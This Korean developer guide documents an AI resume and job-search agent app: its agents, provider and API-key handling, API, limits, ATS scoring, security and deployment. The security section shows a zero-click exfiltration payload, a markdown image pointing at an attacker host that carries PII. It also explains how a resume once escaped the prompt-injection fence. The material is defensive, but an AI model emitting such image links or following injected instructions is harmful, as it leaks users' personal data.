| 3 | jobScoutAgent | 채용공고 웹 검색 | webSearchTool(), get_resume, **report_jobs**, offer_choices | match, analyzer, builder |
| 4 | matchStrategyAgent | 이력서-JD 매칭 분석 | get_resume, fetch_posting, **report_match**, offer_choices | writer, scout |
| 5 | applicationWriterAgent | 커버레터 작성 | get_resume, fetch_posting, offer_choices | builder, scout, match |

Triage 를 뺀 다섯 에이전트의 지시문에는 "Quick answers" 블록이 붙습니다: 답이 2~6개로 좁혀지는 질문은 글로 나열하지
말고 `offer_choices` 를 부른 뒤 짧은 한 문장으로 턴을 끝냅니다. Match · Writer 는 공고 주소를 받으면 `fetch_posting`
을 먼저 부르고, 실패하면 본문을 붙여 달라고 합니다(주소만 보고 추측 금지).

모든 에이전트 지시문에는 공통 블록으로 **오늘 날짜(UTC)** 가 주입됩니다
(`dateRule()`, 매 턴 재평가). 모델은 현재 날짜를 모르므로, 이것이 없으면
공고 신선도·리크루팅 사이클 연도·마감 판단이 전부 학습 시점의 감각으로
표류합니다. Job Scout은 여기에 더해 30일 이내 게시 선호, 지난 사이클 공고
마감 취급, postedDate 추측 금지(출처에 보인 문자열 그대로) 규칙을 따릅니다.

**`report_jobs` / `report_match`가 핵심입니다.** 이 도구들이 `ctx.emitted`를 채워야
`workspace/cards/` 의 `JobCard` 와 `MatchCard` 가 렌더링됩니다. 예전에는 route.ts가 도구 출력 문자열을
`output.includes('"overallScore"')` 같은 방식으로 훑어 구조화 데이터를 *추측*했고,
그 결과 `job_results`·`match_analysis`는 **한 번도 생성되지 않아** 두 컴포넌트가
도달 불가능한 죽은 코드였습니다.

### definitions.ts 정의 순서 (bottom-up, 순환참조 방지)

1. applicationWriterAgent
2. matchStrategyAgent
3. jobScoutAgent
4. resumeAnalyzerAgent
5. resumeBuilderAgent
6. triageAgent

### model-config.ts

```typescript
export const MODEL_CONFIG = {
  get standard() { return getLlmConfig().models.standard; }, // 에이전트 추론, 분석, 파싱, 불릿 개선
  get fast() { return getLlmConfig().models.fast; },         // 현재 미사용. 비용 레버로 유지
};
```

공급자와 모델은 `llm-config.ts` 가 정합니다(2026-11-15). 운영자의 두 공급자는 모두 OpenAI 호환 API 라
base URL · 키 · 모델 이름만 바뀝니다. 방문자 키 전용 공급자 둘(anthropic · google)은 아래 두 번째 표입니다.

| `LLM_PROVIDER` | 키 | standard / fast | 추론 강도 |
|---|---|---|---|
| `openai` (기본) | `OPENAI_API_KEY` | `gpt-5.5` / `gpt-5.4-mini` | 공급자 기본값 |
| `meta` | `META_API_KEY` | `muse-spark-1.3` / 같음 | 에이전트 루프 `low` · 도구 원시 호출 `minimal` |

재정의는 `LLM_MODEL_STANDARD` · `LLM_MODEL_FAST` · `LLM_REASONING_EFFORT` (openai 는 예전
`OPENAI_MODEL_*` 도 읽음). 에이전트 실행은 `getRunner()` 로만 합니다. SDK 전역 `run()` 은
기본 OpenAI 공급자를 쓰므로 공급자 설정을 건너뜁니다.

OpenAI 기본값 두 개는 2026-07-20에 `npm run check:models`로 **실제 추론 호출까지**
검증했습니다. 모델을 바꾸면 같은 스크립트로 다시 확인하세요 (실과금).
대안 목록은 `KNOWN_MODELS`에 있습니다. Meta 호환 실측(스트리밍 · 함수 도구 · 핸드오프 ·
웹 검색 · 응답 체인)은 `llm-config.ts` 머리말과 TECHNICAL.md §3 에 있습니다.

방문자 키(2026-12-01): `LlmProvider = 'openai' | 'meta' | 'anthropic' | 'google'`, `getLlmConfig(env?, user?: { apiKey,
provider })`. 운영자 `LLM_PROVIDER` 는 그대로 openai · meta 만 받고, 운영자의 모델 · 추론 재정의는 방문자 키의 공급자가
운영자 공급자와 같을 때만 따라갑니다.

| 방문자 키 | 공급자 | 부르는 길 | standard / fast | 추론 강도 | `agentLoop` |
|---|---|---|---|---|---|
| `sk-...` | `openai` | 위 표와 같음 | `gpt-5.5` / `gpt-5.4-mini` | 공급자 기본값 | true |
| `sk-ant-...` | `anthropic` | 공식 SDK (`anthropic-client.ts`) | `claude-opus-5-5` / `claude-haiku-5-5` | `output_config.effort` `medium` | false |
| `AIza...` | `google` | OpenAI 호환 주소 `generativelanguage.googleapis.com/v1beta/openai`(Google 문서상 베타)로 기존 Chat Completions | `gemini-4-hydrogen` / `gemini-3.8-flash` | `reasoning_effort` `low` | false |

`fast` 값은 설정에만 있고 지금 부르는 곳이 없습니다. `agentLoop: false` 설정으로 `getRunner()` 를 부르면
`LlmConfigError` 입니다(route 가 그 전에 `KEY_TASKS_ONLY` 로 막으므로 오면 배선 잘못). Anthropic 요청 규칙(thinking ·
temperature 안 보냄, `max_tokens` 16000 이상 · 스트림 64000, 화면으로 흘리지 않는 호출도 모두 스트림으로 받음, 응답 머리까지
90초 · 응답 전체 240초 · 재시도 1번, Opus 서버 쪽 폴백,
`stop_reason` 검사, JSON 지시 한 줄 + `json-extract.ts`)은 TECHNICAL.md §3 에 있습니다.

## API 스펙

### POST /api/agent

**응답은 SSE 스트림입니다** (`text/event-stream`). 성공·실패 모두 같은 형식이라
클라이언트 처리 경로가 하나로 유지됩니다.

Request:
```typescript
interface AgentRequest {
  messages: Array<{ role: 'user' | 'assistant'; content: string }>;
  sessionId: string;
  resumeText?: string;        // 프론트에서 PDF 텍스트 추출 후 전달
  resumeDoc?: ResumeDocument; // 클라이언트가 보관 중인 이력서 정본 (매 턴 왕복)
  lastResponseId?: string;    // 이전 턴의 response ID (공급자 쪽 대화 체인용)
  activeAgentName?: string;   // 현재 활성 에이전트 이름 (다음 턴 시작점)
  language?: 'ko' | 'en';    // 응답 언어 설정 (없으면 'en')
  apiKey?: string;           // 방문자 자기 키(BYOK: OpenAI · Anthropic · Google). 저장 · 기록하지 않음
  inviteCode?: string;       // invite 모드일 때만
  task?: TaskRequest;        // 안내형 작업. 있으면 messages 가 비어도 됨
}
```

`TaskRequest` 는 일곱 가지입니다: `import_resume` · `ats_check`(공고 선택) · `job_search`(조건 칸) · `match` ·
`cover_letter`(어조 · 길이) · `improve_bullets` · `draft_bullets`(메모). 필드 · 상한(`TASK_LIMITS`) · 오류 코드
(`TASK_ERROR_CODES` 여덟 개, `TASK_INVALID` 만 400 이고 나머지는 스트림 안 `error`)는 TECHNICAL.md §5 에 있습니다.
2026-12-01 에 더한 것: `IMPORT_EMPTY`(가져오기가 빈 문서를 내면 가져오기 전 이력서로 되돌리고 멈춤), 출력 한도 전용
`OUTPUT_LIMIT`(작업 코드는 아니고 `KEY_*` 처럼 스트림 안 `error`), 불릿 작업의 항목 `id` 상한 16자 → 64자(이력서 스키마와 같게).
작업도 채팅과 같은 관문(속도 제한 → JSON 전용 → 본문 상한 → 접근 판정)을 지난 뒤에 파싱합니다. 파싱 뒤에는
에이전트 루프를 못 도는 키(Anthropic · Google 방문자 키)로 온 채팅 · `job_search` 를 모델 호출과 스트림 시작 전에
400 `KEY_TASKS_ONLY` 로 돌려보냅니다.

Response는 `data: <JSON>\n\n` 프레임의 연속:
```typescript
type AgentStreamEvent =
  | { type: 'agent'; name: string }            // 활성 에이전트 변경 (handoff 포함). 직행 작업은 표시 에이전트 한 번
  | { type: 'tool_start'; tool: string }       // 도구 실행 시작 (진행 표시용). 직행 작업은 단계 이름
  | { type: 'tool_end'; tool: string }
  | { type: 'delta'; text: string }            // 응답 텍스트 조각 (커버레터 작업은 편지 본문)
  | { type: 'resume'; doc: ResumeDocument }    // 오류로 끝나도 이력서 편집분은 이 이벤트로 먼저 전달
  | { type: 'structured'; data: StructuredData[] } // 오류로 끝날 때만 error 직전에 카드를 살림
  | { type: 'done'; payload: AgentResponse }   // 최종 페이로드
  | { type: 'error'; message: string };

interface AgentResponse {
  output: string;
  activeAgent: string;
  structuredData: StructuredData[]; // 배열: 한 실행에서 공고+매칭이 동시에 나올 수 있음 (ats · match · jobs · posting · bullets · cover letter)
  completedAgents?: string[];       // 실제로 쓰기 도구를 실행한 에이전트만 (서버는 보내지만 화면은 더 이상 안 씀)
  resumeDoc?: ResumeDocument;       // 이번 턴에 이력서가 바뀐 경우에만
  lastResponseId?: string;          // 에이전트 루프만. 직행 작업은 없음
  error?: string;
  usage?: RunUsage;                 // 이번 실행의 토큰 · 웹 검색 수
  choices?: ChoicePrompt;           // offer_choices 로 낸 보기 (에이전트 루프만)
}
```

클라이언트는 `lib/agent-client.ts`의 `streamAgent()`로 소비합니다
(`EventSource`는 GET만 지원해서 직접 파싱합니다).

### AI 사용 스위치 (`lib/access.ts`, 2026-11-15)

요청은 두 키 중 하나로 돕니다. 본문에 `apiKey` 가 있으면 `AGENT_ACCESS` 와 상관없이 그 키(방문자 키,
아래 BYOK)로 돌고, 없으면 운영자 키로 돕니다. 운영자 키는 운영자에게 과금되므로 **기본은 닫힘**입니다.
`AGENT_ACCESS` 가 정확히 `open` 이나 `invite` 일 때만 엽니다(빠지거나 오타면 닫힘).

- `closed`: POST 를 503 `AGENT_CLOSED` 로 거절
- `invite`: 본문의 `inviteCode` 가 `AGENT_INVITE_CODE`(공백 없는 ASCII 12자 이상, 상수 시간 비교)와 같을 때만 허용, 아니면 403 `INVITE_REQUIRED`
- `open`: 누구나 (레이트 리밋 등 다른 상한은 그대로)

검사는 레이트 리밋 · JSON 전용 · 본문 크기 상한 뒤, 작업 파싱과 메시지 검증 전에 하므로 거절된 요청은 모델에도 공고
주소에도 닿지 않습니다.
초대 코드와 키를 헤더가 아니라 본문으로 받는 것은 Workers Logs 가 헤더 값을 저장하기 때문입니다.
`GET /api/agent` 는 `{ access, byok }` 만 돌려주고(no-store, 모델 호출 없음) 랜딩 배지와
작업 공간(입력창 · 모델이 필요한 행동) 잠금이 이 값을 씁니다. 바꾸려면 `npx wrangler secret put AGENT_ACCESS`,
재배포 없이 다음 요청부터 적용됩니다.

### 방문자 키 BYOK (2026-11-16 · 12-01 세 회사)

- `AGENT_BYOK=off` 면 403 `BYOK_DISABLED`, 그 밖의 값이나 빈 값이면 받습니다.
- 키 앞머리로 공급자를 정합니다(`lib/key-shape.ts`, 서버 · 화면 공용 순수 모듈): `sk-ant-` 는 Anthropic,
  `AIza` 는 Google, 그 밖의 `sk-` 는 OpenAI. 모양은 `^sk-ant-[A-Za-z0-9_-]{20,300}$` · `^AIza[A-Za-z0-9_-]{30,60}$` ·
  `^sk-[A-Za-z0-9_-]{20,300}$` 이고 어느 것도 아니면 400 `KEY_INVALID` 입니다. `decideAccess` 가 승인에 `provider` 를
  싣고, 브라우저도 같은 규칙으로 거릅니다.
- 버튼 작업 여섯 가지(`import_resume` · `ats_check` · `match` · `improve_bullets` · `draft_bullets` · `cover_letter`)는
  세 회사 키 모두 됩니다. 자유 채팅 · `job_search` · 채팅으로 만들기는 에이전트 루프라 OpenAI 키(또는 열린 운영자
  키)에서만 됩니다. 서버는 그런 요청을 400 `KEY_TASKS_ONLY` 로 돌려보내고(`app/api/agent/route.ts`), 화면은 먼저
  잠급니다: 입력창 글 칸, 런처 · 레일 · 작업 메뉴의 공고 찾기와 런처 · 레일의 대화로 만들기, 공고 검색 칩, 보기 막대(숨김),
  다시 시도(`lib/session/key-access.ts` · `use-agent-session.ts` 의 `tasksOnly` · `blockedByKey` · `retryLocked`). 기준은
  실제로 보내질 키라 운영자 키로 도는 요청은 잠그지 않습니다. `KEY_TASKS_ONLY` 를 받아도 키는 지우지 않습니다.
- 키 입력 칸은 하나(`name="api-key"`)이고 붙여 넣으면 어느 회사 키로 읽혔는지와 되는 일을 바로 보여 줍니다.
- 브라우저는 키를 sessionStorage 에만 두고 요청 본문에 실어 보냅니다. 이름은 OpenAI 키만 받던 때의 `moa-openai-key`
  그대로입니다(바꾸면 열려 있던 탭의 키가 사라집니다).
- 서버는 요청마다 `getLlmConfig(env, { apiKey, provider })` 로 그 공급자의 기본값 설정을 만들고(`LLM_MODEL_*`
  재정의는 운영자 공급자가 같을 때만), OpenAI 키의 Runner 는 캐시하지 않고 Anthropic 클라이언트는 호출마다 만듭니다.
  도구 · 파이프라인의 직접 호출은 `ctx.llm` 으로 같은 설정을 받습니다.
- 키와 이력서 · 공고 내용은 그 키를 발급한 회사로만 갑니다. 과금도 그 키에 붙습니다(Opus 요청이 서버 쪽 폴백으로
  다른 모델의 답을 받으면 그 모델 요금).
- 키 오류는 `KEY_REJECTED` · `KEY_QUOTA` · `KEY_NO_MODEL` 로 알리고(`provider-errors.ts`, Gemini 는 가짜 키에 400
  `INVALID_ARGUMENT` 를 돌려줌), 로그는 `redactSecrets`(`lib/redact.ts`)로 키 모양을 가립니다(`sk-ant***` ·
  `AIza***`). 시작 로그에는 `provider=` 와 `key=user|operator` 만 남깁니다.
- 키를 바꾸면 대화 사슬(`lastResponseId`)은 다른 OpenAI 계정에 있으므로 클라이언트가 끊습니다.

### 요청 제한

- `MAX_MESSAGES = 50`, `MAX_MESSAGE_CHARS = 12_000`, `MAX_RESUME_TEXT = 60_000`
- `MAX_BODY_SIZE = 1_000_000`: **읽으면서 센 바이트로 판정**하고 넘는 순간 끊습니다(`lib/read-body.ts`).
  `content-length` 헤더만 보면 `Transfer-Encoding: chunked`일 때 헤더가 없어
  `Number(null ?? 0)` → 0 → 검사를 그냥 통과했고, 통째로 읽은 뒤에 재면 큰 본문이 메모리를 먼저 차지합니다.
- POST 는 `Content-Type: application/json` 만 받습니다(415). 다른 사이트가 preflight 없이 보내는
  text/plain · 폼 요청을 막습니다.
- `MAX_TURNS = 20`: 에이전트 루프 상한 (역방향 handoff가 생겨 상향)
- `MAX_WEB_SEARCHES_PER_REQUEST = 8`: 유료 웹 검색 회로 차단기. 프롬프트 상한은 3이지만
  실측상 한 응답에서 6회까지 버스트하므로, 8을 넘으면 턴 반복 폭주로 보고 실행을 중단합니다.
- 클라이언트도 전송 이력을 `MAX_HISTORY_MESSAGES = 50`으로 자릅니다 (`lib/types.ts` 공용 상수).
  긴 세션이 1MB 본문 상한(413)에 걸려 전송 불능이 되는 것을 막습니다.
- **Rate Limiting**: Cloudflare `RATE_LIMITER` 바인딩 (60초 / 20회).
  바인딩이 없으면 인메모리로 강등되며, Workers에서는 isolate별이라 신뢰할 수 없습니다.
- 작업 입력은 `TASK_LIMITS`(`lib/tasks/parse.ts`)까지 자릅니다: 공고 본문 20,000자 · 주소 2,000자 · 메모 4,000자 ·
  항목 id 64자 등.
- 도구 · 파이프라인의 한 번에 받는 호출(`callText` · `callJson`)은 시도당 90초(`REQUEST_TIMEOUT_MS`, 예전 45초),
  스트림은 90초, 요청 전체는 300초. Claude 호출은 응답 머리까지 90초 · 응답 전체 240초.
- 공고 읽기는 페이지당 8초 · 1.5MB · 리다이렉트 3번, 정리한 본문 20,000자. `report_jobs` 의 링크 확인은 앞 10건을 건당 6초로, 공급자 보드(Greenhouse · Lever · Ashby) API 로만.

### 핵심 타입

```typescript
interface ATSAnalysis {
  overallScore: number;  // 0-100
  sections: {
    formatCompatibility: { score: number; maxScore: 20; issues: string[]; suggestions: string[] };
    keywordOptimization: { score: number; maxScore: 25; matched: string[]; missing: string[] };
    achievementQuality: { score: number; maxScore: 20; weakBullets: string[]; improved: string[] };
    structuralCompleteness: { score: number; maxScore: 15; present: string[]; missing: string[] };
    readability: { score: number; maxScore: 10; issues: string[] };
    grammar: { score: number; maxScore: 10; errors: string[] };
  };
  topStrengths: string[];
  criticalImprovements: string[];
  // 키워드 25점을 무엇에 견줬는가 (목표 직무 또는 공고)
  target?: { kind: 'role'; role: string } | { kind: 'posting'; company: string; title: string };
}

interface MatchAnalysis {
  matchScore: number;  // 0-100
  keywordGap: { matched: string[]; missing: string[] };
  skillMatch: {
    required: { met: string[]; unmet: string[]; percentage: number };  // percentage 는 코드가 다시 계산
    preferred: { met: string[]; unmet: string[]; percentage: number };
  };
  // target: 서버가 locateBullet 으로 찾은 불릿 위치. 있으면 화면의 [적용] 이 모델 없이 바꿈
  resumeEdits: Array<{ section: string; original: string; suggested: string; reason: string; target?: BulletTarget }>;
  summary?: string; company?: string; role?: string; posting?: PostingSummary;  // 직행 매칭
}

interface JobSearchResult {
  company: string;
  position: string;
  location: string;
  type: 'remote' | 'onsite' | 'hybrid';
  url: string;
  requirements: string[];
  estimatedMatch: number;
  // 주 사용자는 미국 취업 자격이 없는 한국 국적자입니다.
  // no-sponsorship 공고는 매칭률과 무관하게 지원 불가라 카드에 배지로 표시합니다.
  sponsorship?: 'sponsors' | 'no-sponsorship' | 'unknown';
  // 출처가 보여 준 게시일/경과 원문 ("2026-07-15", "3 weeks ago"). 추측 금지,
  // 없으면 빈 문자열이며 카드에 표시하지 않습니다 (신선도 신호).
  postedDate?: string;
  // 서버가 카드 전에 링크를 열어 본 결과. 닫힌 링크는 카드에서 빠지므로 두 값뿐
  linkStatus?: 'live' | 'unverified';
}

// 공고 · 선택지 · 불릿 대안 · 커버레터 타입(PostingInput · ResolvedPosting · PostingSummary · ChoicePrompt ·
// BulletSuggestions · CoverLetter)은 lib/types.ts 에 있습니다.

// 이력서 정본: lib/resume/schema.ts의 Zod 스키마에서 파생됩니다.
// (예전의 느슨한 ParsedResume를 대체)
interface ResumeDocument {
  basics: { name; email; phone; location; linkedin; github; website; summary };  // 전부 string
  education: Array<{ id; school; degree; major; gpa; location; startDate; endDate; highlights }>;
  experience: Array<{ id; company; title; location; startDate; endDate; current; bullets }>;
  projects: Array<{ id; name; role; url; tech; startDate; endDate; bullets }>;
  skills: { languages: string[]; frameworks: string[]; tools: string[]; other: string[] };
  targetRole: string;
  version: 1;
}
```

**모든 필드에 기본값이 있어 부분 이력서도 항상 유효합니다**: 작성 중 어느 시점에
저장·렌더링해도 깨지지 않습니다. 리스트 항목에 `id`가 있어 특정 항목만 수정할 수 있습니다.
`coerceResume(unknown)`은 절대 throw하지 않고, 실패 시 빈 이력서를 반환합니다.

## 디자인 시스템

- **모드**: 다크 기본 (`<html class="dark">`), 라이트 전환 가능
- **액센트**: 에메랄드 (#10B981 / oklch(0.765 0.177 163.22))
- **배경**: slate-950 계열
- **폰트**: Geist Sans (본문), Geist Mono (코드). 이력서 종이 · 인쇄만 Latin Modern (`public/fonts/lm/`, LaTeX 와 같은 파일)
- **아이콘**: lucide-react
- **애니메이션**: Tailwind transition/animate만 (framer-motion X)
- **감성**: 미니멀 AI SaaS, 전문적이면서 깔끔
- **다국어**: en (기본, 접두사 없음) · ko (`/ko` 접두사). 문구는 src/lib/i18n.ts, 주소 규칙은
  src/lib/locale-path.ts. 내부 링크는 `useLanguage().href("/agent")` 처럼 만들고 경로를 직접 쓰지 않는다

## 작업 경계

| 영역 | 담당 |
|------|------|
| 프론트엔드 + 백엔드 전체 | Claude Code |

## ATS 채점 설계 (제품의 핵심 숫자)

`lib/resume/ats.ts`의 65점은 **결정론적 규칙**입니다. 다음 원칙을 지키세요:

- **동사 판정은 허용 목록이 아니라 형태론.** 예전에 63개짜리 목록을 썼다가
  Wrote·Owned·Mentored·Containerized·Benchmarked를 전부 감점했고, 잘 쓴
  이력서의 **최고 불릿들이 "약한 불릿"으로 사용자에게 표시**됐습니다.
  → `isStrongVerb()`: 약한 동사 차단 + 불규칙 과거형 + `-ed` 규칙.
- **수치 판정은 단위를 포함.** `\d{2,}`는 `240ms`·`500GB`를 놓치고
  연도(`2025`)·버전(`Java 17`)은 성과로 잘못 셌습니다.
  → `hasQuantity()`: 성과 아닌 숫자를 먼저 제거한 뒤 단위·대상 패턴을 인정.
- **학력 highlights는 성과 불릿이 아닙니다.** 수강 과목은 동사로 시작할 이유가
  없는데 예전에는 함께 채점해 모든 신입을 이중 감점했습니다.
- **테스트는 절대값으로.** 상대 비교("정량적 > 모호함")만 하면 채점기가 좋은
  이력서에 9.8/20을 주는 동안에도 전부 통과합니다. 실제 점수를 못박으세요.

## 보안

- **CSP** (`next.config.ts`): `img-src`가 핵심입니다. 프롬프트 인젝션에 성공해도
  `![](https://공격자/?d=<PII>)` 무클릭 유출이 막힙니다. 1차 방어는 `MessageBubble`이
  마크다운 이미지를 아예 렌더링하지 않는 것입니다.
- **프롬프트 울타리** (`lib/agents/sanitize.ts`): 신뢰할 수 없는 텍스트는
  `fence()`로 감쌉니다. 데이터 안의 닫는 마커를 **먼저 제거**합니다.
  (제거하지 않으면 이력서에 마커 한 줄만 넣어 울타리를 빠져나갈 수 있었습니다.)
- **시스템 프롬프트에 사용자 값을 넣지 않습니다**: `resumeState()`는 값이 아니라
  유무(`set`/`MISSING`)만 노출합니다. 실제 값이 필요하면 모델이 `get_resume`을
  호출하고, 그 결과는 시스템 프롬프트가 아닌 도구 출력 위치로 들어갑니다.
- **pdfjs는 로컬 번들**: CDN ESM import에는 SRI를 걸 수 없어, CDN이 오염되면
  우리 오리진에서 임의 코드가 실행되고 localStorage의 이력서를 읽을 수 있었습니다.
- 인쇄용 iframe은 `sandbox="allow-same-origin allow-modals"`: 스크립트 실행 차단.
- **공고 읽기는 SSRF 의 문입니다**: 주소는 `lib/postings/url-guard.ts`(https · 기본 포트 · IP 리터럴 · 예약 이름 ·
  자기 도메인 거절)를 지나고, 리다이렉트는 `fetch-page.ts` 가 손으로 따라가며 홉마다 다시 검사합니다. LinkedIn ·
  Indeed · Glassdoor 는 약관이 자동 수집을 막아 읽지 않습니다(`POSTING_BLOCKED_HOST`, 화면이 본문 붙여넣기로 안내).
- **CSP `form-action 'self' https://www.overleaf.com`**: Overleaf 열기가 새 탭으로 폼을 보내는 외부 한 곳입니다.
  받는 쪽이 사용자 자신의 Overleaf 계정이라 공격자가 고를 수 있는 유출처가 아닙니다.
- **`.tex` 는 모든 값을 `escapeLatex` 로**: `\input{...}` 같은 값이 명령이 되면 컴파일하는 쪽의 파일을 읽는 통로가 됩니다.

## 배포

### ⚠️ 빌드는 반드시 webpack으로 (`next build --webpack`)

Next 16의 `next build`는 기본이 **Turbopack**인데, 그 산출물은
OpenNext의 청크 번들링과 호환되지 않습니다. 청크 파일이 디스크에 복사되고
번들이 참조까지 하는데도 런타임에 못 찾습니다:

```
ChunkLoadError: Failed to load chunk
  server/chunks/ssr/[root-of-the-server]__1oxu-6s._.js
```

증상이 **빌드가 아니라 배포 후 500**으로 나타나기 때문에 특히 위험합니다.
`package.json`의 `build` 스크립트가 `--webpack`을 붙이고 있으니 지우지 마세요.
(이 프로젝트는 원래 `next dev`도 `--webpack`으로 돌리고 있었습니다.)

### ⚠️ GitHub 푸시 = 자동 배포

Cloudflare Workers Builds가 이 저장소에 연결되어 있어 **`main`에 푸시하면
자동으로 빌드·배포됩니다.** 즉 푸시 자체가 프로덕션 배포입니다.
푸시 전에 반드시 로컬 workerd에서 확인하세요:

```bash
npm run cf:preview     # cf:build + wrangler dev (실제 workerd)
```

`npm run check`(타입·테스트·next build)는 **workerd를 전혀 검증하지 않습니다.**
Turbopack 청크 문제도, wasm 번들링 문제도 여기서는 안 잡힙니다.

```bash
npm run cf:deploy    # cf:build → wrangler deploy
```

⚠️ **`npx @opennextjs/cloudflare build`를 직접 실행하지 마세요.**
OpenNext는 빌드 시점에 `.env*`를 읽어 `.open-next/cloudflare/next-env.mjs`에
값을 그대로 구워 넣습니다. 로컬에서 그냥 빌드하면 **실제 API 키가 배포되는
워커 번들에 포함됩니다.**

런타임 우선순위 자체는 안전합니다: `init.js`가 Cloudflare 시크릿을 먼저 넣고
구워진 값은 `??=`로 폴백 처리하므로 `wrangler secret`이 이깁니다. 그래도
시크릿이 산출물에 남으면 **키를 교체해도 구워진 값이 이어받아** 교체가
불완전해집니다.

`scripts/cf-build.mjs`가 빌드 동안 `.env*` 4종(`.env`, `.env.production`,
`.env.local`, `.env.production.local`)을 잠시 치우고, 끝난 뒤 번들에 시크릿이
없는지 검증합니다. 발견되면 빌드를 실패시킵니다. `AGENT_ACCESS` 가 구워져도 실패시킵니다
(런타임 시크릿이 없을 때 구워진 `open` 이 이어받아 닫힘 기본값이 무너지기 때문).

## 검증 방법

```bash
npm run check          # typecheck + vitest 733개(파일 46) + next build (webpack)
npm run verify:free    # cf:preview 대상, 과금 없는 다섯 (browser 21 / a11y 50 / flows 110 / canvas 54 / probe-task 15, 공고 주소를 주면 16)
npm run verify:local   # cf:preview 대상 4종 하네스 (browser 21 / a11y 50 / checkmarks 7 / e2e 33)
npm run verify:prod    # 프로덕션 a11y + e2e (실과금, 배포 후 1회)
npm run check:models   # 설정된 모델이 실제로 호출되는지 확인 (실과금)
```

free 다섯의 숫자는 2026-12-01 값입니다. probe-task 는 OpenAI · Anthropic · Google 에 가짜 키 요청을 보냅니다(키 거절이라 무료).
공고 주소를 주면 서버가 그 공고를 실제로 읽고, 모델이 한 번도 답하지 않았으니 공고 본문이 돌아오지 않아야 통과입니다.
checkmarks 7 · e2e 33 은 2026-07-21 값입니다(2026-11-30 가지에서는 모델 호출이라 돌리지 않음). checkmarks 는
화면이 `completedAgents` 를 더는 쓰지 않아 다시 써야 하고, e2e 에는 안내형 작업 시나리오가 없습니다(Phase 2).

vitest는 순수 로직(스키마/병합, 렌더러, ATS 규칙, 의도 감지, i18n 패리티, 작업 파싱, 공고 읽기, 다음 행동 규칙,
LaTeX · Jake 렌더러, 종이 쪽 수)과 모킹된 실행 경로(analyze_ats 울타리, 가짜 모델로 도는 직행 파이프라인, 라우트
관문 순서)를 다룹니다. 실제 LLM이 도는 경로는 `scripts/verify/`의 하네스가 실 workerd·실 브라우저에서 검증합니다.
LaTeX 컴파일 · 종이 대조 하네스는 저장소에 없습니다(TECHNICAL.md §7 · §12).

## 완성 상태 (2026년 7월 기준)

### 완성됨
- **이력서 정본 파이프라인**: Zod 스키마 → 부분 패치 도구 → 결정론적 렌더 → PDF/DOCX/MD/JSON
- **실시간 편집 패널**: 필드 직접 수정, 완성도 게이지, 편집분이 다음 턴에 에이전트로 전달
- **SSE 스트리밍**: 텍스트 델타 + 도구 진행 상황 + 실시간 handoff 표시 + 중지 버튼
- 하이브리드 ATS 채점 (규칙 65 / LLM 35): 같은 이력서는 항상 같은 점수
- 구조화 출력으로 공고 · 매칭 카드 렌더링 (2026-11-30 부터 `workspace/cards/` 의 JobCard · MatchCard)
- 로케일별 동적 instructions (사용자 입력에 언어 지시문을 끼워 넣던 방식 제거)
- localStorage 이력서 영속화 (`useSyncExternalStore`): 새로고침해도 유지
- 프롬프트 인젝션 방어 (사용자 데이터 구분자 + 지시문의 데이터 취급 규칙)
- 채팅 기본 플로우, PDF 첨부, 채용공고 검색, 다국어, 테마, 모바일 최적화
- ARIA 접근성, XSS 방지, 요청 제한
- Cloudflare 배포 설정 + 네이티브 레이트리미터 바인딩
- MIT LICENSE

### 위 항목의 런타임 검증 상태 (2026-07-21 기준 전부 완료)

과거 이 절은 "크레딧 부족으로 LLM 경로 미검증" 목록이었습니다. 이후 전부 실측했습니다:

- [x] `npm run check:models`: gpt-5.5 / gpt-5.4-mini 실추론 호출 확인 (2026-07-20)
- [x] `webSearchTool()`: gpt-5.5에서 동작. 한 응답에서 최대 6회 버스트 실측
      (그래서 라우트에 요청당 8회 회로 차단기가 있습니다)
- [x] 6개 에이전트 end-to-end 체인: `e2e.mjs` 5개 시나리오 33건이 로컬 workerd와
      프로덕션에서 통과
- [x] 브라우저 인쇄 PDF: `browser.mjs`가 우리 렌더러의 PDF를 우리 파서로 왕복 검증
- [x] `RATE_LIMITER` 바인딩: 프로덕션에서 활성 (wrangler.toml, 20req/60s)

### 2026-11-30 `feat/guided-workspace` 에서 더한 것 (2026-12-01 main · 실제 모델 호출로는 미검증)

- 안내형 작업 7종(`body.task`)과 직행 파이프라인, 공고 링크 읽기(Greenhouse · Lever · Ashby · JSON-LD · 본문),
  `report_jobs` 링크 확인, `offer_choices` · `fetch_posting`, 작업 공간 화면(레일 · 런처 · 진행 목록 · 카드 · 양식 ·
  캔버스), 한 장짜리 LaTeX 이력서(`.tex` · Overleaf 열기 · 같은 모양 미리보기와 PDF)
- 유닛 테스트 · 가짜 모델 · 모의 SSE 로만 확인했습니다. 실제 호출로만 볼 수 있는 것(공급자 스트림 형식, 새 도구
  스키마의 strict 통과, 프롬프트 품질, 에이전트가 새 도구 지시를 따르는지, 링크 확인 지연)은 Phase 2 입니다.
- 위 `browser.mjs` 왕복 검사의 입력은 2026-07-21 에 옛 인쇄 렌더러로 만든 고정 파일(`scripts/verify/fixture-resume.html`)
  이라, 지금의 Jake 판 PDF 를 왕복하지 않습니다.
- LaTeX 는 tectonic(XeTeX 계열)으로만 컴파일해 봤습니다. pdfLaTeX(Overleaf 기본 엔진)와 Overleaf 실제 제출,
  Safari · Firefox 의 종이 계측은 확인하지 못했습니다.
- 2026-12-01: 방문자 키가 Anthropic(Claude) · Google(Gemini) 키도 받습니다(버튼 작업 여섯 가지만). 가짜 키로만
  확인했고, 실제 Claude · Gemini 키로 볼 것은 TECHNICAL.md §14 에 있습니다.
